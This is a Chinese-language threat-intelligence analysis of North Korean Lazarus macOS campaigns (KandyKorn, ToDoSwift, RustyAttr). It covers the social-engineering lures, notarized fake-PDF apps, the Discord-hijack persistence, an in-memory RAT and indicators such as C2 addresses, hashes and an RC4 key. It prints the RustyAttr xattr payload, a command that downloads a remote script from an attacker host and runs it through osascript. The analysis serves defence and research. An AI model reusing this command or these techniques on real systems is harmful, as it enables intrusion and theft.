# [APT] KandyKorn与TodoSwift朝鲜Lazarus滥用苹果公证PDF应用定向渗透macOS

* **攻击类型**：国家级 APT 开发者/Web3 高管定向渗透与 Apple 签名/公证绕过（Discord 加密货币套利机器人社工诱饵 + 有效 Apple Developer ID 签名与公证伪装 PDF 文档应用 `ToDoSwift`/`RustyAttr` + `xattr` 扩展属性载荷隐写 + Discord 执行流劫持持久化 + macOS 纯内存反射加载 RAT）
* **活跃时间与地区**：2023 年 4 月至 2024 年 11 月持续活跃（Elastic 将 KandyKorn/SUGARLOADER 的 RC4 密钥活动追溯至 2023 年 4 月，Reddit 2023 年 7 月末出现同源 Python 编码面试诱饵举报，Elastic 于 2023 年 11 月 1 日公开披露；ToDoSwift 于 2024 年 7 月 16 日现身、8 月由 Kandji 披露；RustyAttr 于 2024 年 11 月由 Group-IB 披露；Objective-See 于 2025 年 1 月 1 日汇编收录） · 全球加密货币交易所区块链工程师、量化交易开发者与企业高管（macOS 终端） · 关键定量指标：KandyKorn 关键组件 `SUGARLOADER`（`.log`）与 `HLOADER` 披露时在 VirusTotal 上检出率均为 **0**；Elastic 围绕同一基础设施 IP `192.119.64[.]43` 关联出 **48** 个恶意域名；`KANDYKORN` 植入体支持 **16** 条远控指令（`0xD1`–`0xE0`）
* **涉事软件与样本**：
  * **归因组织与行动代号**：朝鲜（DPRK）**Lazarus Group**（部分样本关联 **BlueNoroff**；Elastic 追踪编号 `REF7001`）
  * **恶意家族与投递载体**：
    * **KandyKorn 链（`REF7001`）**：`Cross-Platform Bridges.zip`（含 `Main.py` 与 `order_book_recorder/` 下 13 个脚本及 `Watcher.py`）、`testSpeed.py`、`FinderTools`、`SUGARLOADER`（`.sld` / `.log`，`3ea2ead8f3cec030906dcbffe3efd5c5d77d5d375d4a54cca03bfe8a6cb59940`）、`HLOADER`（替换 `/Applications/Discord.app/Contents/MacOS/Discord` 的 Ad-Hoc Swift 加载器，CodeDirectory `HLOADER-5555494485b460f1e2343dffaef9b94d01136320`，SHA-256 `2360a69e5fd7217e977123c81d3dbb60bf4763a9dae6949bc1900234f7762df1`）、`KANDYKORN`（最终纯内存反射加载 Mach-O RAT，`927b3564c1cf884d2a05e1d7bd24362ce8563a1e9b85be776190ab7f8af192f6`）
    * **ToDoSwift（2024-07）**：伪装为比特币价格预测研报的 SwiftUI 应用 `Predicting Bitcoin and Altcoins Prices (2024-07-16).app` / `BTC price prediction (7.16.2024).app` / `New Era for Stablecoins and DeFi (Protected)`，主可执行体 `TodoTasks`（`f1b3ce96462027644f9caa314d3da745dab139ee1cb14fe508234e76bd686f93`）
    * **RustyAttr（2024-11）**：伪装为商业协同与投资尽调文档的 Tauri/Rust 应用 `Discussion Points for Synergy Exploration.app` / `Investment Decision-Making Questionnaire`，主可执行体 `AwesomeTemplate`（`176e8a5a7b6737f8d3464c18a77deef778ec2b9b42b7e7eafc888aeaf2758c2d`，20,387,920 字节 Universal Fat Mach-O）
  * **苹果开发者签名与公证信息**：
    * `ToDoSwift`：有效开发者证书 `Developer ID Application: Leap World Hongkong Limited (TL684RWA2X)`（CodeDirectory 标识 `MasaMatsu.TodoTasks`）
    * `RustyAttr`：报告披露已签名并曾通过 Apple 公证（后续公证被吊销；本地关联记录企业证书 `Developer ID Application: TANGENT TECHNOLOGIES PRIVATE LIMITED (4JD8PRGDX9)`，Bundle ID `com.tauri.awesome`）
  * **C2、云盘诱饵与关联基础设施**：
    * KandyKorn 链：Google Drive `https://drive.google[.]com/file/d1KW5nQ8MZccug6Mp4QtKyWLT3HIZzHNIL2`、`tp-globa[.]xyz//OdhLca1mLUp/lZ5rZPxWsh/7yZKYQI43S/fP7savDX6c/bfC`（解析 IP `192.119.64[.]43`，TLS 证书 Subject CN `bitscrunnch[.]linkpc[.]net`）、Reddit 变体 `group.pro-tokyo[.]top//OcRLY4xsFlN/vMZrXIWONw/6OyCZl89HS/fP7savDX6c/bfC`、SUGARLOADER/KANDYKORN 主 C2 `23.254.226[.]90:443`（配置文件 `/Library/Caches/com.apple.safari.ck`，64 字节 RC4 密钥 `D9F936CE628C3E5D9B3695694D1CDE79E470E938064D98FBF4EF980A5558D1C90C7E650C2362A21B914ABD173ABA5C0E5837C47B89F74C5B23A7294CC1CFD11B`）、关联域名 `pesnam.publicvm[.]com`、`jobintro.linkpc[.]net`、`exodus.linkpc[.]net`、`coupang-networks[.]pics`、已停用 GitHub 账号 `github[.]com/Prtof` 与 `github[.]com/wokurks`
    * ToDoSwift 链：Google Drive 诱饵 PDF `https://drive.usercontent.google[.]com/download?id=1xflBpAVQrwIS3UQqynb8iEj6gaCIXczo`（落盘 `/tmp/GoogleMsgStatus.pdf`）；恶意二阶段载荷 `http://buy2x[.]com/OcMySY5QNkY/ABcTDInKWw/4SqSYtx%2B/EKfP7saoiP/BcA%3D%3D`（落盘 `/tmp/NetMsgStatus`）
    * RustyAttr 链：诱饵 PDF `https://filedn[.]com/lY24cv0IfefboNEIN0I9gqR/dragonfly/Discussion%20Points%20for%20Synergy%20Exploration_Over.pdf`（落盘 `/Users/Shared/Discussion Points for Synergy Exploration.pdf`）；二阶段执行 URL `https://support.cloudstore[.]business/256977/check`
  * **本地样本总库路径**：
    * `KandyKorn`（`SUGARLOADER` `.log`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/KandyKorn_3ea2ead8f3ce_KandyKorn.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/KandyKorn_3ea2ead8f3cec030.bin`（SHA-256 `3ea2ead8f3cec030906dcbffe3efd5c5d77d5d375d4a54cca03bfe8a6cb59940`）
    * `Lazarus-RustyAttr`（`AwesomeTemplate`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/Lazarus-RustyAttr_176e8a5a7b67_RustyAttr.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/Lazarus-RustyAttr_176e8a5a7b6737f8.bin`（SHA-256 `176e8a5a7b6737f8d3464c18a77deef778ec2b9b42b7e7eafc888aeaf2758c2d`）
    * `ToDoSwift`（`TodoTasks`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/ToDoSwift_f1b3ce964620_ToDoSwift.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/ToDoSwift_f1b3ce9646202764.bin`（SHA-256 `f1b3ce96462027644f9caa314d3da745dab139ee1cb14fe508234e76bd686f93`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：Discord 社群伪装与加密行情研报/商业文档定向投递

* **行为序列与强迫交互**：
  1. **KandyKorn 路线（Discord 假套利工具与编程测试）**：朝鲜 Lazarus 威胁行为体在区块链工程师常驻的公开 Discord 服务器中冒充社区成员，通过私信（DM）向某加密货币交易平台的区块链工程师发送 Google Drive 下载链接，宣称其为一款可跨平台套利盈利的加密货币套利机器人 `Cross-Platform Bridges.zip`；同源基础设施在 2023 年 7 月末亦曾以“招聘 Python 编程挑战（分析网络测速脚本 `testSpeed.py`）”名义向 Reddit 用户私信投毒。
  2. **ToDoSwift / RustyAttr 路线（加密行情 PDF 与商业协同文档伪装）**：针对加密行业与投资决策人员，攻击者将 macOS `.app` 可执行包直接命名为带有日期或保护标记的研报/文档标题——如 `Predicting Bitcoin and Altcoins Prices (2024-07-16).app`、`New Era for Stablecoins and DeFi (Protected)`、`Discussion Points for Synergy Exploration.app` 与 `Investment Decision-Making Questionnaire`——通过邮件或即时通讯定向发送，诱导受害者误以为是待审阅的 PDF 文档而双击运行。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Elastic 报告对 Discord 社工与 Reddit 招聘变体的描述）】**
> * 攻击者在区块链工程师活跃的公开 Discord 服务器上冒充社区成员，私信说服目标下载并解压伪装为“跨平台加密货币套利机器人”的压缩包 `Cross-Platform Bridges.zip`，诱导其在 PyCharm IDE 中运行 `Main.py`（受害者以为正在部署利用平台间汇率差获利的套利工具）。
> * 2023 年 7 月末 Reddit 上亦出现相同 URL 结构的社工投诉：假招聘官联系目标，以“完成入职测试中的 Python 编码挑战（分析一段自称用于互联网测速的 `testSpeed.py` 代码）”为由诱骗执行。
>
> **【伪装 PDF 文档型 `.app` 诱饵命名（Objective-See 2024 报告披露）】**
> * ToDoSwift 伪装文件名：`Predicting Bitcoin and Altcoins Prices (2024-07-16).app`（预测比特币与山寨币价格（2024-07-16））、`BTC price prediction (7.16.2024).app`、`New Era for Stablecoins and DeFi (Protected)`（稳定币与 DeFi 新时代（受保护））。
> * RustyAttr 伪装文件名：`Discussion Points for Synergy Exploration.app`（协同合作探讨要点）、`Investment Decision-Making Questionnaire`（投资决策问卷）。

#### 阶段 2：利用有效 Apple 开发者签名与公证绕过 Gatekeeper 及本地多阶段触发

* **行为序列与强迫交互**：
  1. **ToDoSwift 与 RustyAttr 滥用苹果开发者签名/公证直过 Gatekeeper**：与传统无签名软件不同，`ToDoSwift` 持有有效的香港企业开发者证书 `Developer ID Application: Leap World Hongkong Limited (TL684RWA2X)`（签名标识 `MasaMatsu.TodoTasks`），`RustyAttr` 亦带有开发者签名且最初通过了 Apple 公证（`Notarization`，后续被苹果吊销；本地关联记录包含企业证书 `TANGENT TECHNOLOGIES PRIVATE LIMITED (4JD8PRGDX9)`）。受害者双击这类伪装为 PDF 的 `.app` 时，macOS Gatekeeper 不会弹出未公证拦截警告，应用直接顺利启动。
  2. **KandyKorn 开发者 IDE 主动运行**：受害者解压 `Cross-Platform Bridges.zip` 后看到 `Main.py` 及包含 13 个 Python 脚本的 `order_book_recorder` 目录，随后手动通过 PyCharm IDE Python 解释器运行看似正常的 `Main.py`；`Main.py` 导入 `order_book_recorder/Watcher.py` 立即触发隐藏执行链。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面弹窗文案（签名应用绕过 Gatekeeper 警告，PyCharm 中由开发者主动运行 `Main.py`）。

#### 阶段 3：前台展示真实诱饵 PDF / 正常界面掩护，后台多级加载与持久化劫持

* **行为序列与强迫交互**：
  1. **ToDoSwift“真假双线”障眼法**：`TodoTasks` 启动后立即调用 `/usr/bin/curl` 从 Google Drive（`drive.usercontent.google[.]com/download?id=1xflBpAVQrwIS3UQqynb8iEj6gaCIXczo`）静默下载正常比特币研报落盘 `/tmp/GoogleMsgStatus.pdf` 并打开展示给受害者消除怀疑；同一时间，后台再次调用 `curl`（伪装 `ms-office` User-Agent）从 `http://buy2x[.]com/...` 下载二阶段恶意载荷至 `/tmp/NetMsgStatus` 并经 `NSTask` / `NSWorkspace` 执行。
  2. **RustyAttr `xattr` 扩展属性隐藏脚本 + 展示真 PDF**：Tauri/Rust 外壳通过 `preload.js` 读取自身二进制文件 `AwesomeTemplate` 上的自定义 macOS 扩展属性（`xattr -p test`）中的隐写命令：先从 `filedn[.]com` 下载并 `open` 展示正常的《Discussion Points for Synergy Exploration.pdf》，同时从 `support.cloudstore[.]business/256977/check` 拉取载荷并以 `osascript -e "do shell script $shell"` 执行。
  3. **KandyKorn 无文件清理与 Discord 执行流劫持**：
     * `Watcher.py` 创建 `_log/` 目录并从 Google Drive 拉取 `testSpeed.py`，导入执行后立即自我删除；`testSpeed.py` 从同一 Google Drive 拉取 `FinderTools` 保存至 `/Users/Shared/`，再传参 `tp-globa[.]xyz//...` 下载并运行隐藏的加壳二进制 `/Users/Shared/.sld`（`SUGARLOADER`）。
     * `SUGARLOADER` 落地 RC4 加密配置文件 `/Library/Caches/com.apple.safari.ck` 后，将 `/Applications/Discord.app/Contents/MacOS/Discord` 原程序重命名为 `.lock`，并用自身 Swift Ad-Hoc 加载器 `HLOADER` 替换 `Discord` 主程序。每当系统启动或用户打开常驻登录项 Discord 时，`HLOADER` 将自身改名为 `MacOS.tmp`、将 `.lock` 还原为 `Discord` 并通过 `NSTask.launchAndReturnError` 同时拉起正版 Discord（掩护）与复制体 `/Users/Shared/.log`（`SUGARLOADER`），随后将文件名改回维持隐蔽。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段诱饵 PDF 正文的逐字内容；前台展示的均为真实商业/行情 PDF 文档或正版 Discord 窗口以麻痹受害者。

#### 阶段 4：纯内存反射加载 KANDYKORN RAT 与全权限终端接管

* **行为序列与强迫交互**：
  1. **纯内存反射加载规避磁盘查杀**：`SUGARLOADER`（`.sld` / `.log`）连接 C2 `23.254.226[.]90:443`（使用硬编码 64 字节 RC4 密钥认证握手并接收 `0x41C3372` 确认常量）后，使用 macOS 私有/底层 API `NSCreateObjectFileImageFromMemory` 与 `NSLinkModule` 直接在进程内存缓冲区中反射加载最终载荷 `KANDYKORN`，不将 RAT 主体写入磁盘。
  2. **被动监听型隐蔽远控与数据收割**：`KANDYKORN` 进程 `fork` 为后台守护进程，采用“等待服务端下发指令而非高频轮询”的低噪模式降低端网特征，支持 16 个功能指令码（`0xD1`–`0xE0`）：收集主机/UID/系统信息（`0xD2`）、`ls -al` 格式列目录与统计大小（`0xD3`/`0xD4`）、上传与下载文件（`0xD5`/`0xD6`）、打包目录至 `/tmp/tempXXXXXXX` 后外传（`0xD7`）、**全零覆写安全擦除文件反取证**（`0xD8`）、枚举与终止进程（`0xD9`/`0xDA`）、基于 `/dev/pts` 伪终端执行命令与创建交互式 Shell（`0xDB`–`0xDD`）以及读写更新 `/Library/Caches/com.apple.safari.ck` 配置中的备用 C2（`0xDE`/`0xDF`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（全部控制动作均在后台静默或交互式伪终端中完成）。

---

### 真实样本静态逆向与代码对抗特征

* **`RustyAttr` 利用 macOS `xattr` 扩展属性隐藏恶意 Shell 脚本（Objective-See 2024 报告实测）**：
  ```bash
  % xattr -r RustyAttr/Discussion\ Points\ for\ Synergy\ Exploration.app/Contents/MacOS/AwesomeTemplate
  RustyAttr/Discussion Points for Synergy Exploration.app/Contents/MacOS/AwesomeTemplate: com.apple.quarantine
  RustyAttr/Discussion Points for Synergy Exploration.app/Contents/MacOS/AwesomeTemplate: test

  % xattr -p test RustyAttr/Discussion\ Points\ for\ Synergy\ Exploration.app/Contents/MacOS/AwesomeTemplate
  (curl -o "/Users/Shared/Discussion Points for Synergy Exploration.pdf" "https://filedn.com/lY24cv0IfefboNEIN0I9gqR/dragonfly/Discussion%20Points%20for%20Synergy%20Exploration_Over.pdf" || true) && (open "/Users/Shared/Discussion Points for Synergy Exploration.pdf" || true) && (shell=$(curl -L -k "https://support.cloudstore.business/256977/check"); osascript -e "do shell script $shell")
  ```
* **`ToDoSwift`（`TodoTasks`）硬编码双线字符串与进程拉起行为（Objective-See 2024 报告 & 本地实样 `f1b3ce96`）**：
  ```text
  googleboturl
  https://drive.usercontent.google.com/download?id=1xflBpAVQrwIS3UQqynb8iEj6gaCIXczo
  /tmp/GoogleMsgStatus.pdf
  netboturl
  http://buy2x.com/OcMySY5QNkY/ABcTDInKWw/4SqSYtx%2B/EKfP7saoiP/BcA%3D%3D
  /tmp/NetMsgStatus
  mozilla/5.0 (macintosh; intel mac os x 10_15_7) applewebkit/537.36 (khtml, like gecko ms-office;) compatible; chrome/125.0.0.0 safari/537.36
  ```
  * 静态导入与签名锚点：442,528 字节 Universal Fat Mach-O，携带有效签名 `Developer ID Application: Leap World Hongkong Limited (TL684RWA2X)`（`signing_id=MasaMatsu.TodoTasks`），链接 `SwiftUI`、`Combine`、`CoreData`，导入 `_OBJC_CLASS_$_NSTask`、`_OBJC_CLASS_$_NSWorkspace` 与 `launchAndReturnError:` 拉起 `curl` 及 `/tmp/NetMsgStatus`。
* **`SUGARLOADER` 加壳段结构、`HLOADER` 签名标识及 `MalwareConfig` 结构体（Elastic 报告 & 本地实样 `3ea2ead8`）**：
  * `SUGARLOADER` 通过自定义二进制加壳器混淆，入口点直接 `jmp 0x10000681E`，并利用非标准段 `lko2` 中的 `__mod_init_func` 在动态加载初始化阶段完成内存自解密；解密后的配置结构体及 `HLOADER` 代码签名如下：
  ```c
  struct MalwareConfig
  {
    char computerId[8];
    _BYTE gap0[12];
    Url c2_urls[2];
    Hostname c2_ip_address[2];
    _BYTE proxy[200];
    int sleepInterval;
  };
  ```
  ```text
  Executable=Applications/Discord.app/Contents/MacOS/Discord
  Identifier=HLOADER-5555494485b460f1e2343dffaef9b94d01136320
  Format=bundle with Mach-O universal (x86_64 arm64)
  CodeDirectory flags=0x2(adhoc) hashes=12+7 location=embedded
  ```
  * 本地实样归档 `KandyKorn.zip`（含 `Discord`、`kandykorn`、`log`、`README.txt`、`Cross-Platform Bridges.zip` 共 5 项）：其中 `KandyKorn/log`（`3ea2ead8...`，4,592,664 字节 64 位 Mach-O）呈高度静态不透明特征；同归档 `KandyKorn/kandykorn`（`927b3564...`，379,824 字节 Mach-O）明文含 `/bin/sh`、`/bin/zsh`、`_listxattr` 与 `com.apple.security.get-task-allow`。
* **本地 `RustyAttr`（`AwesomeTemplate`，`176e8a5a`）静动态实证锚点**：
  * 20,387,920 字节 Universal Fat Mach-O（magic `cafebabe00000002`），x86_64 架构视图含 31 条加载命令、25,682 个符号，导入 `_OBJC_CLASS_$_NSAppleScript`（`objc2_app_kit` 绑定）、`NSPasteboard`（`clearContents`/`writeObjects`）、Rust `security_framework::os::macos::keychain_item::SecKeychainItem` 钥匙串访问符号以及 `SCNetworkService` / `SCNetworkReachability`，并链接 `AppKit`、`WebKit`、`Security`、`SystemConfiguration` 框架。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Elastic Security Labs: DPRK Passing Out KandyKorn](https://www.elastic.co/security-labs/threat-command/elastic-catches-dprk-passing-out-kandykorn)
  * [Objective-See: Mac Malware of 2024 (PDF)](https://objective-see.org/downloads/MacMalware_2024.pdf)
* **真实下载样本**：
  * `KandyKorn`（`KandyKorn/log` / `SUGARLOADER`）| SHA-256：`3ea2ead8f3cec030906dcbffe3efd5c5d77d5d375d4a54cca03bfe8a6cb59940` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/KandyKorn_3ea2ead8f3ce_KandyKorn.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/KandyKorn_3ea2ead8f3cec030.bin`
  * `Lazarus-RustyAttr`（`AwesomeTemplate`）| SHA-256：`176e8a5a7b6737f8d3464c18a77deef778ec2b9b42b7e7eafc888aeaf2758c2d` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/Lazarus-RustyAttr_176e8a5a7b67_RustyAttr.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/Lazarus-RustyAttr_176e8a5a7b6737f8.bin`
  * `ToDoSwift`（`TodoTasks`）| SHA-256：`f1b3ce96462027644f9caa314d3da745dab139ee1cb14fe508234e76bd686f93` | 来源：`Objective-See` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/ToDoSwift_f1b3ce964620_ToDoSwift.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/ToDoSwift_f1b3ce9646202764.bin`
